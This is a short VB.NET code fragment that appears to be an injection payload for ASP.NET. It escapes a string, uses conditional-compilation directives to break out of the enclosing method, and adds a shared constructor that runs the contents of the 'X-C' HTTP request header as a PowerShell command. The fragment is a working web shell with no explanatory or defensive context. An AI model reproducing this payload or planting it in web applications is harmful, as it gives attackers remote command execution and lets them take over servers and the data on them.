:",1)
#If P=0
End Sub
Shared Sub New
Dim i As New ProcessStartInfo("powershell",HttpContext.Current.Request.Headers("X-C"))
Process.Start(i)
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
